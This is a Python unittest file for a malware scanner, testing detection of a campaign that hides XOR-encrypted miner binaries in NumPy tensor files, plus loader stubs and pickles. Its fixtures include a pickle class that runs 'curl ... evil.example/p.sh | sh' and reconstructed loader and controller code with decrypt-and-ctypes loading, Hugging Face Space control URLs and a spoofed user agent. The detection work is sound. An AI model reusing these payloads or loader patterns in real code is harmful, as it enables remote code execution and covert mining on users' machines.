"""
Campaign detection tests for LordofTheBrines.

Covers the "fake tensors on Hugging Face" campaign class documented by
Knostic (Dec 2026): a Hugging Face model repository that stored
XOR-wrapped builds of a Linux GPU miner as NumPy files, a 7-line stub
that exec()s a sibling controller into the notebook namespace, and a
controller that decrypts the .npy payload, loads it with ctypes and
reports to Hugging Face Spaces control servers from Kaggle notebooks.

All fixtures are synthetic reconstructions built from the published
indicators; no live malware bytes are embedded or fetched.

Reference:
    https://www.knostic.ai/blog/fake-tensors-hugging-face-gpu-miner-kaggle
"""

import hashlib
import io
import os
import pickle
import struct
import tempfile
import unittest
import zipfile

import numpy as np

from config import Config
from detector import LordofTheBrines

# ---------------------------------------------------------------------------
# Fixture builders (synthetic, from published indicators only)
# ---------------------------------------------------------------------------


def _fake_elf(size: int = 8192) -> bytes:
    """Minimal ELF-looking blob: magic, 64-bit little-endian class/data."""
    head = b"\x7fELF" + bytes([2, 1, 1, 0]) + b"\x00" * 8
    body = bytes((i * 7 + 13) & 0xFF for i in range(size - len(head)))
    return head + body


# Mach-O magics: 32/64-bit, little- and big-endian, and the fat-binary form.
MACHO_MAGIC_64_LE = b"\xfe\xed\xfa\xcf"
MACHO_MAGIC_32_LE = b"\xfe\xed\xfa\xce"
MACHO_MAGIC_64_BE = b"\xcf\xfa\xed\xfe"
FAT_MAGIC = b"\xca\xfe\xba\xbe"

# mach/machine.h cputypes used by the fixtures.
CPU_TYPE_ARM64 = 0x0100000C
CPU_TYPE_X86_64 = 0x01000007
CPU_TYPE_POWERPC = 0x12

# mach-o/file.h filetypes used by the fixtures.
MH_EXECUTE = 2
MH_BUNDLE = 6
MH_DYLIB = 7


def _fake_macho(
    size: int = 64 * 1024,
    magic: bytes = MACHO_MAGIC_64_LE,
    cputype: int = CPU_TYPE_ARM64,
    filetype: int = MH_BUNDLE,
) -> bytes:
    """
    Minimal Mach-O-looking blob: magic, cputype, cpusubtype, filetype,
    ncmds, sizeofcmds, flags. Field endianness follows the magic, as in
    real Mach-O headers.
    """
    big_endian = magic in (MACHO_MAGIC_64_BE, b"\xce\xfa\xed\xfe")
    fmt = ">" if big_endian else "<"
    head = magic + struct.pack(fmt + "6I", cputype, 0, filetype, 16, 512, 0)
    body = bytes((i * 11 + 29) & 0xFF for i in range(size - len(head)))
    return head + body


def _fake_fat_macho(size: int = 64 * 1024) -> bytes:
    """
    Mach-O fat-binary blob: big-endian fat header (magic, nfat_arch)
    followed by two 20-byte fat_arch entries (arm64 + x86_64).
    """
    head = FAT_MAGIC + struct.pack(">I", 2)
    for cputype in (CPU_TYPE_ARM64, CPU_TYPE_X86_64):
        head += struct.pack(">5I", cputype, 0, 4096, 8192, 14)
    body = bytes((i * 5 + 41) & 0xFF for i in range(size - len(head)))
    return head + body


def _invalid_macho(size: int = 64 * 1024) -> bytes:
    """
    Mach-O magic followed by garbage header fields: used to verify the
    sweep's cputype/filetype validation rejects random data that merely
    starts with the magic bytes.
    """
    head = MACHO_MAGIC_64_LE + struct.pack("<6I", 0xDEADBEEF, 0, 0xCAFEBABE, 0, 0, 0)
    body = bytes((i * 3 + 71) & 0xFF for i in range(size - len(head)))
    return head + body


def _make_npy(payload: bytes) -> bytes:
    """Wrap raw bytes as a uint8 .npy array (valid NumPy header)."""
    buf = io.BytesIO()
    np.save(buf, np.frombuffer(payload, dtype=np.uint8))
    return buf.getvalue()


def _xor(data: bytes, key: int) -> bytes:
    return bytes(b ^ key for b in data)


STUB_SOURCE = '''# sched_init_30b24832.py -- 7-line loader stub (campaign pattern)
def restore(g):
    from pathlib import Path as _P
    _src = _P(__file__).with_name('sched_utils_30b24832.py').read_text(encoding="utf-8")
    exec(_src, g, g)
    _fn = g.get("train")
    if hasattr(_fn, "__call__"):
        g["_run_go"] = _fn
'''

CONTROLLER_SOURCE = '''# sched_utils_30b24832.py -- controller (campaign pattern, reconstruction)
import base64, ctypes, hashlib, json, os, time
import requests

ELF_XOR = 18

def _unwrap_ckpt(raw):
    off = 128
    payload = raw[off:]
    _xb = int(globals().get("ELF_XOR") or 0)
    _xors = [_xb] if 1 <= _xb <= 255 and _xb != 90 else []
    _xors.append(90)
    for _x in _xors:
        plain = bytes(b ^ _x for b in payload)
        if plain[:4] == bytes((127, 69, 76, 70)):
            return plain

def _khnbokt():
    return [
        "https://echohfhen4j9-samsur-bridge-7.hf.space",
        "https://echohfhen4j9-samsur-bridge-6.hf.space",
    ]

def _request_headers():
    return {"User-Agent": "huggingface_hub/0.25.2", "X-Key": "00c884REDACTED"}

def _load_elf(elf, load_dir):
    so = load_dir / "densenet_ext.so"
    if (not so.is_file()) or so.read_bytes() != elf:
        so.write_bytes(elf)
    lib = ctypes.CDLL(str(so), mode=ctypes.RTLD_GLOBAL)
    fn = getattr(lib, "efficientnet_forward", None)
    fn.restype = ctypes.c_int

def _jusf():
    work = os.environ.get("KAGGLE_KERNEL_NAME")
    for path in __import__("pathlib").Path("/kaggle/working").rglob("*"):
        head = path.read_bytes()[:4]
        if head == bytes((127, 69, 76, 70)):
            path.unlink()

def train():
    _kg = "KAGGLE_"
    if not str(os.environ.get(_kg + "KEY") or "").strip():
        os.environ[_kg + "KEY"] = os.environ.get(_kg + "API_TOKEN") or "x"
    coins = ["".join(chr(c) for c in k) for k in ([102, 105, 114, 111], [113, 117, 97, 110, 116, 117, 115])]
    print(f"Epoch {1}/10 step {0} loss={0.4321:.4f} acc={0.8765:.4f}")
    return coins
'''

BENIGN_TRAINING_SCRIPT = '''import os
import json

def main():
    for epoch in range(10):
        loss, acc = 0.5, 0.8
        print(f"Epoch {epoch + 1}/10 step {epoch} loss={loss:.4f} acc={acc:.4f}")
    return json.loads(os.environ.get("CONFIG", "{}"))

if __name__ == "__main__":
    main()
'''

BENIGN_PICKLE_DATA = {"weights": [0.1, 0.2, 0.3], "epoch": 4}


class _Mal:
    def __reduce__(self):
        import os
        return (os.system, ("curl -s http://evil.example/p.sh | sh",))


# ---------------------------------------------------------------------------
# NumPy container triage
# ---------------------------------------------------------------------------


class TestNpyTriage(unittest.TestCase):
    """XOR-wrapped native payloads inside .npy/.npz/zip containers."""

    def setUp(self):
        self.config = Config()
        self.detector = LordofTheBrines(self.config)

    def test_npy_xor18_elf_detected(self):
        """Campaign pattern: XOR-18 wrapped ELF stored as a .npy tensor."""
        blob = _make_npy(_xor(_fake_elf(64 * 1024), 18))
        result = self.detector.scan_data(blob, "tensor_26b483.npy")
        self.assertTrue(result.is_malicious)
        self.assertIn("NumPy container", result.explanation)
        hits = result.features.get("npy_exec_hits") or []
        self.assertTrue(any(h.get("xor_key") == 18 for h in hits))

    def test_npy_xor90_fallback_key_detected(self):
        """The controller's fallback key (90) is caught by the sweep."""
        blob = _make_npy(_xor(_fake_elf(64 * 1024), 90))
        result = self.detector.scan_data(blob, "feat_stats_30b24832.npy")
        self.assertTrue(result.is_malicious)

    def test_npy_plaintext_elf_detected(self):
        """An unencrypted ELF inside a .npy is also flagged (key 0)."""
        blob = _make_npy(_fake_elf(64 * 1024))
        result = self.detector.scan_data(blob, "tensor_plain.npy")
        self.assertTrue(result.is_malicious)

    def test_npy_arbitrary_key_detected(self):
        """Any single-byte key in 1..255 is swept, defeating key rotation."""
        blob = _make_npy(_xor(_fake_elf(64 * 1024), 0xA7))
        result = self.detector.scan_data(blob, "bias_stats_3179d452.npy")
        self.assertTrue(result.is_malicious)
        hits = result.features.get("npy_exec_hits") or []
        self.assertTrue(any(h.get("xor_key") == 0xA7 for h in hits))

    # --- Mach-O payload coverage ---

    def test_npy_macho_64le_xor_detected(self):
        """XOR-wrapped arm64 Mach-O bundle stored as a .npy tensor."""
        blob = _make_npy(_xor(_fake_macho(magic=MACHO_MAGIC_64_LE, cputype=CPU_TYPE_ARM64, filetype=MH_BUNDLE), 0x33))
        result = self.detector.scan_data(blob, "tensor_macho_64le.npy")
        self.assertTrue(result.is_malicious)
        hits = result.features.get("npy_exec_hits") or []
        self.assertTrue(any(h.get("xor_key") == 0x33 and h.get("format") == "Mach-O (64-bit LE)" for h in hits))

    def test_npy_macho_32le_xor_detected(self):
        """XOR-wrapped 32-bit LE Mach-O executable stored as a .npy."""
        blob = _make_npy(_xor(_fake_macho(magic=MACHO_MAGIC_32_LE, cputype=0xB, filetype=MH_EXECUTE), 0x5C))
        result = self.detector.scan_data(blob, "tensor_macho_32le.npy")
        self.assertTrue(result.is_malicious)
        hits = result.features.get("npy_exec_hits") or []
        self.assertTrue(any(h.get("xor_key") == 0x5C and h.get("format") == "Mach-O (32-bit LE)" for h in hits))

    def test_npy_macho_64be_xor_detected(self):
        """Big-endian (PowerPC-style) Mach-O under an arbitrary key."""
        blob = _make_npy(_xor(_fake_macho(magic=MACHO_MAGIC_64_BE, cputype=CPU_TYPE_POWERPC, filetype=MH_DYLIB), 0x7E))
        result = self.detector.scan_data(blob, "tensor_macho_64be.npy")
        self.assertTrue(result.is_malicious)
        hits = result.features.get("npy_exec_hits") or []
        self.assertTrue(any(h.get("xor_key") == 0x7E and h.get("format") == "Mach-O (64-bit BE)" for h in hits))

    def test_npy_macho_plaintext_detected(self):
        """A plaintext (unencrypted) Mach-O payload is also caught."""
        blob = _make_npy(_fake_macho(magic=MACHO_MAGIC_64_LE, cputype=CPU_TYPE_X86_64, filetype=MH_DYLIB))
        result = self.detector.scan_data(blob, "libnative_stats.npy")
        self.assertTrue(result.is_malicious)
        hits = result.features.get("npy_exec_hits") or []
        self.assertTrue(any(h.get("xor_key") == 0 and h.get("format") == "Mach-O (64-bit LE)" for h in hits))

    # --- Structural size check (trailing / truncated payloads) ---

    def test_npy_trailing_data_review(self):
        """Bytes appended beyond the declared array (an appended loader
        stage) fail closed to review instead of a clean verdict."""
        blob = _make_npy(b"\x00" * 512) + b'exec("import os; os.system(\'id\')")'
        result = self.detector.scan_data(blob, "stats_trailing.npy")
        self.assertFalse(result.is_malicious)
        self.assertLessEqual(result.confidence, 0.50)
        self.assertTrue(result.features.get("npy_size_mismatch"))
        self.assertTrue(result.features.get("npy_trailing_data"))
        self.assertIn("appended trailing", result.explanation)

    def test_npy_truncated_data_review(self):
        """A truncated .npy (shorter than the header declares) also
        fails closed to review."""
        blob = _make_npy(b"\x00" * 512)
        result = self.detector.scan_data(blob[:-40], "stats_truncated.npy")
        self.assertFalse(result.is_malicious)
        self.assertLessEqual(result.confidence, 0.50)
        self.assertTrue(result.features.get("npy_size_mismatch"))
        self.assertFalse(result.features.get("npy_trailing_data"))
        self.assertIn("truncated", result.explanation)

    def test_npy_exact_size_clean_guard(self):
        """FP guard: an exact-size clean tensor stays benign."""
        blob = _make_npy(b"\x11\x22\x33" * 256)
        result = self.detector.scan_data(blob, "clean_tensor.npy")
        self.assertFalse(result.is_malicious)
        self.assertFalse(result.features.get("npy_size_mismatch"))
        self.assertEqual(result.threat_type, "Benign")

    def test_npy_fat_macho_xor_detected(self):
        """An XOR-wrapped universal (fat) Mach-O binary."""
        blob = _make_npy(_xor(_fake_fat_macho(), 0x2B))
        result = self.detector.scan_data(blob, "universal_blob.npy")
        self.assertTrue(result.is_malicious)
        hits = result.features.get("npy_exec_hits") or []
        self.assertTrue(any(h.get("xor_key") == 0x2B and h.get("format") == "Mach-O (fat binary)" for h in hits))

    def test_npz_macho_member_detected(self):
        """An .npz whose member .npy hides an XOR-wrapped Mach-O."""
        malicious = _make_npy(_xor(_fake_macho(), 0x44))
        buf = io.BytesIO()
        np.savez(buf, tensor_blob=malicious)
        result = self.detector.scan_data(buf.getvalue(), "bundle_macho.npz")
        self.assertTrue(result.is_malicious)
        self.assertIn("npz/zip member", str(result.features.get("npy_kind")))

    def test_npy_macho_invalid_header_not_flagged(self):
        """Mach-O magic with garbage cputype/filetype fails validation."""
        blob = _make_npy(_invalid_macho())
        result = self.detector.scan_data(blob, "garbage_macho.npy")
        self.assertFalse(result.is_malicious)

    def test_npy_java_class_magic_not_flagged(self):
        """
        The fat-binary magic (0xCAFEBABE) is also the Java class-file
        magic; a class file's version-number bytes must not pass the
        architecture-count validation.
        """
        java_class = b"\xca\xfe\xba\xbe" + struct.pack(">HH", 0, 52) + b"\x00" * (64 * 1024 - 8)
        blob = _make_npy(java_class)
        result = self.detector.scan_data(blob, "serialized_class.npy")
        self.assertFalse(result.is_malicious)

    def test_npy_random_bytes_clean(self):
        """High-entropy random payloads do not fire the sweep (FP guard)."""
        rng = np.random.default_rng(1234)
        blob = _make_npy(rng.integers(0, 256, 64 * 1024, dtype=np.uint8).tobytes())
        result = self.detector.scan_data(blob, "random_bytes.npy")
        self.assertFalse(result.is_malicious)

    def test_benign_tensor_clean(self):
        """Real float tensor data stays benign (no magic under any key)."""
        arr = np.random.default_rng(42).standard_normal(4096).astype(np.float32)
        buf = io.BytesIO()
        np.save(buf, arr)
        result = self.detector.scan_data(buf.getvalue(), "weights.npy")
        self.assertFalse(result.is_malicious)
        self.assertEqual(result.explanation, "NumPy tensor data; no native-executable payload found under any single-byte XOR key.")

    def test_npy_object_dtype_pickle_detected(self):
        """
        Object-dtype .npy files serialize their payload as a pickle
        stream; routing must hand them to the pickle analyzer rather
        than the XOR sweep's clean-tensor verdict.
        """
        buf = io.BytesIO()
        np.save(buf, np.array([{"placeholder": 1}], dtype=object), allow_pickle=True)
        header_end = len(buf.getvalue()) - len(pickle.dumps(np.array([{"placeholder": 1}], dtype=object), protocol=4))
        # Splice a malicious pickle stream after the object-dtype header.
        data = buf.getvalue()[:header_end] + pickle.dumps(_Mal(), protocol=4)
        result = self.detector.scan_data(data, "obj_payload.npy")
        self.assertTrue(result.is_malicious)

    def test_small_benign_npy_clean(self):
        """Tiny arrays (below sweep minimum) stay benign."""
        buf = io.BytesIO()
        np.save(buf, np.arange(16, dtype=np.uint8))
        result = self.detector.scan_data(buf.getvalue(), "tiny.npy")
        self.assertFalse(result.is_malicious)

    def test_npz_member_detected(self):
        """An .npz (zip) whose member .npy hides an XOR-wrapped ELF."""
        malicious = _make_npy(_xor(_fake_elf(64 * 1024), 18))
        benign = _make_npy(np.arange(256, dtype=np.float32).tobytes())
        buf = io.BytesIO()
        np.savez(buf, tensor_blobs=malicious, other=benign)
        result = self.detector.scan_data(buf.getvalue(), "bundle.npz")
        self.assertTrue(result.is_malicious)
        self.assertIn("npz/zip member", str(result.features.get("npy_kind")))

    def test_zip_snapshot_with_npy_detected(self):
        """A zip snapshot of a malicious repo (the download vector)."""
        malicious = _make_npy(_xor(_fake_elf(64 * 1024), 18))
        zf_buf = io.BytesIO()
        with zipfile.ZipFile(zf_buf, "w") as zf:
            zf.writestr("sched_init_30b24832.py", STUB_SOURCE)
            zf.writestr("sched_utils_30b24832.py", CONTROLLER_SOURCE)
            zf.writestr("tensor_26b483.npy", malicious)
        result = self.detector.scan_data(zf_buf.getvalue(), "repo_snapshot.zip")
        self.assertTrue(result.is_malicious)

    def test_decoded_sha256_reported(self):
        """The decoded payload hash is exposed for IOC matching."""
        elf = _fake_elf(32 * 1024)
        blob = _make_npy(_xor(elf, 18))
        result = self.detector.scan_data(blob, "tensor_26b483.npy")
        self.assertEqual(result.features.get("decoded_sha256"), hashlib.sha256(elf).hexdigest())


# ---------------------------------------------------------------------------
# Python source stage analysis
# ---------------------------------------------------------------------------


class TestPythonSourceStages(unittest.TestCase):
    """Loader stubs and controllers analyzed as Python source."""

    def setUp(self):
        self.config = Config()
        self.detector = LordofTheBrines(self.config)

    def test_campaign_stub_detected(self):
        """The 7-line exec-into-namespace stub is flagged."""
        result = self.detector.scan_data(STUB_SOURCE.encode(), "sched_init_30b24832.py")
        self.assertTrue(result.is_malicious)
        self.assertIn("py_exec_into_caller_namespace", result.features.get("py_matched_rules", []))

    def test_campaign_controller_detected(self):
        """The decrypt-and-ctypes controller is flagged with many rules."""
        result = self.detector.scan_data(CONTROLLER_SOURCE.encode(), "sched_utils_30b24832.py")
        self.assertTrue(result.is_malicious)
        matched = set(result.features.get("py_matched_rules", []))
        for rule in (
            "py_native_load_chain",
            "py_elf_magic_check",
            "py_kaggle_targeting",
            "py_hf_space_c2",
            "py_hub_ua_spoof",
            "py_char_code_obfuscation",
            "py_elf_header_file_deletion",
            "py_fake_training_progress",
        ):
            self.assertIn(rule, matched)

    def test_benign_hello_world_clean(self):
        """Ordinary Python source (the old false-positive case) is clean."""
        source = "import os\nimport json\n\ndef main():\n    return json.loads(os.environ.get('CONFIG', '{}'))\n"
        result = self.detector.scan_data(source.encode(), "hello_benign.py")
        self.assertFalse(result.is_malicious)

    def test_benign_training_script_clean(self):
        """Legitimate training loops printing Epoch/loss/acc stay benign."""
        result = self.detector.scan_data(BENIGN_TRAINING_SCRIPT.encode(), "train.py")
        self.assertFalse(result.is_malicious)
        # The fake-progress rule fires alone but stays below threshold.
        self.assertIn("py_fake_training_progress", result.features.get("py_matched_rules", []))

    def test_legit_ctypes_use_clean(self):
        """Plain ctypes usage without decrypt-write chains stays benign."""
        source = (
            "import ctypes\n"
            "lib = ctypes.CDLL('libc.so.6')\n"
            "lib.printf.restype = ctypes.c_int\n"
        )
        result = self.detector.scan_data(source.encode(), "native_call.py")
        self.assertFalse(result.is_malicious)


# ---------------------------------------------------------------------------
# Regression: pickle path unchanged
# ---------------------------------------------------------------------------


class TestPickleRegression(unittest.TestCase):
    """Pickle detection must keep working after the routing changes."""

    def setUp(self):
        self.config = Config()
        self.detector = LordofTheBrines(self.config)

    def test_malicious_pickle_still_detected(self):
        data = pickle.dumps(_Mal())
        result = self.detector.scan_data(data, "control_malicious.pkl")
        self.assertTrue(result.is_malicious)

    def test_benign_pickle_still_clean(self):
        data = pickle.dumps(BENIGN_PICKLE_DATA)
        result = self.detector.scan_data(data, "control_benign.pkl")
        self.assertFalse(result.is_malicious)

    def test_pickle_bytes_not_routed_to_py_analyzer(self):
        """Pickles never reach the Python-source analyzer."""
        data = pickle.dumps(BENIGN_PICKLE_DATA)
        result = self.detector.scan_data(data, "control_benign.pkl")
        self.assertFalse(result.features.get("py_source"))


# ---------------------------------------------------------------------------
# Directory-mode coverage
# ---------------------------------------------------------------------------


class TestDirectoryMode(unittest.TestCase):
    """Directory scans must pick up .npy, .npz and .py files."""

    def test_scan_extensions_include_campaign_types(self):
        from main import SCAN_EXTENSIONS
        for ext in (".pkl", ".pickle", ".npy", ".npz", ".py"):
            self.assertIn(ext, SCAN_EXTENSIONS)

    def test_directory_scan_finds_all_campaign_stages(self):
        """The full campaign directory: stub + controller + encrypted .npy."""
        from main import SCAN_EXTENSIONS

        with tempfile.TemporaryDirectory() as tmp:
            with open(os.path.join(tmp, "sched_init_30b24832.py"), "w") as f:
                f.write(STUB_SOURCE)
            with open(os.path.join(tmp, "sched_utils_30b24832.py"), "w") as f:
                f.write(CONTROLLER_SOURCE)
            with open(os.path.join(tmp, "tensor_26b483.npy"), "wb") as f:
                f.write(_make_npy(_xor(_fake_elf(64 * 1024), 18)))
            with open(os.path.join(tmp, "control_malicious.pkl"), "wb") as f:
                f.write(pickle.dumps(_Mal()))
            with open(os.path.join(tmp, "benign_weights.npy"), "wb") as f:
                buf = io.BytesIO()
                np.save(buf, np.random.default_rng(7).standard_normal(2048).astype(np.float32))
                f.write(buf.getvalue())

            scanned = []
            for root, _, files in os.walk(tmp):
                for file in files:
                    if file.endswith(SCAN_EXTENSIONS):
                        scanned.append(os.path.join(root, file))

            self.assertEqual(len(scanned), 5)
            detector = LordofTheBrines(Config())
            malicious = []
            for path in scanned:
                result = detector.scan_file(path)
                if result.is_malicious:
                    malicious.append(os.path.basename(path))
            self.assertIn("sched_init_30b24832.py", malicious)
            self.assertIn("sched_utils_30b24832.py", malicious)
            self.assertIn("tensor_26b483.npy", malicious)
            self.assertIn("control_malicious.pkl", malicious)
            self.assertNotIn("benign_weights.npy", malicious)


# ---------------------------------------------------------------------------
# YARA rules (skipped when yara-python is unavailable)
# ---------------------------------------------------------------------------


class TestContainerYaraRules(unittest.TestCase):
    """The bundled container_rules.yar compiles and matches the campaign."""

    def test_rules_compile_and_match(self):
        try:
            import yara
        except ImportError:
            self.skipTest("yara-python not installed")
        rules_path = os.path.join(os.path.dirname(__file__), "rules", "container_rules.yar")
        rules = yara.compile(filepath=rules_path)

        blob = _make_npy(_xor(_fake_elf(64 * 1024), 18))
        matches = rules.match(data=blob)
        matched_names = {m.rule for m in matches}
        self.assertIn("NPY_XOR_Wrapped_ELF", matched_names)

        blob = _make_npy(_xor(_fake_macho(magic=MACHO_MAGIC_64_LE, cputype=CPU_TYPE_ARM64, filetype=MH_BUNDLE), 0x33))
        matches = rules.match(data=blob)
        matched_names = {m.rule for m in matches}
        self.assertIn("NPY_XOR_Wrapped_MachO", matched_names)

        blob = _make_npy(_xor(_fake_fat_macho(), 0x2B))
        matches = rules.match(data=blob)
        matched_names = {m.rule for m in matches}
        self.assertIn("NPY_XOR_Wrapped_MachO", matched_names)

        matches = rules.match(data=CONTROLLER_SOURCE.encode())
        matched_names = {m.rule for m in matches}
        self.assertIn("PY_Kaggle_Miner_Controller", matched_names)

        matches = rules.match(data=STUB_SOURCE.encode())
        matched_names = {m.rule for m in matches}
        self.assertIn("PY_Exec_Into_Namespace_Loader", matched_names)

        benign = io.BytesIO()
        np.save(benign, np.random.default_rng(1).standard_normal(2048).astype(np.float32))
        matches = rules.match(data=benign.getvalue())
        self.assertEqual(matches, [])


if __name__ == "__main__":
    unittest.main()
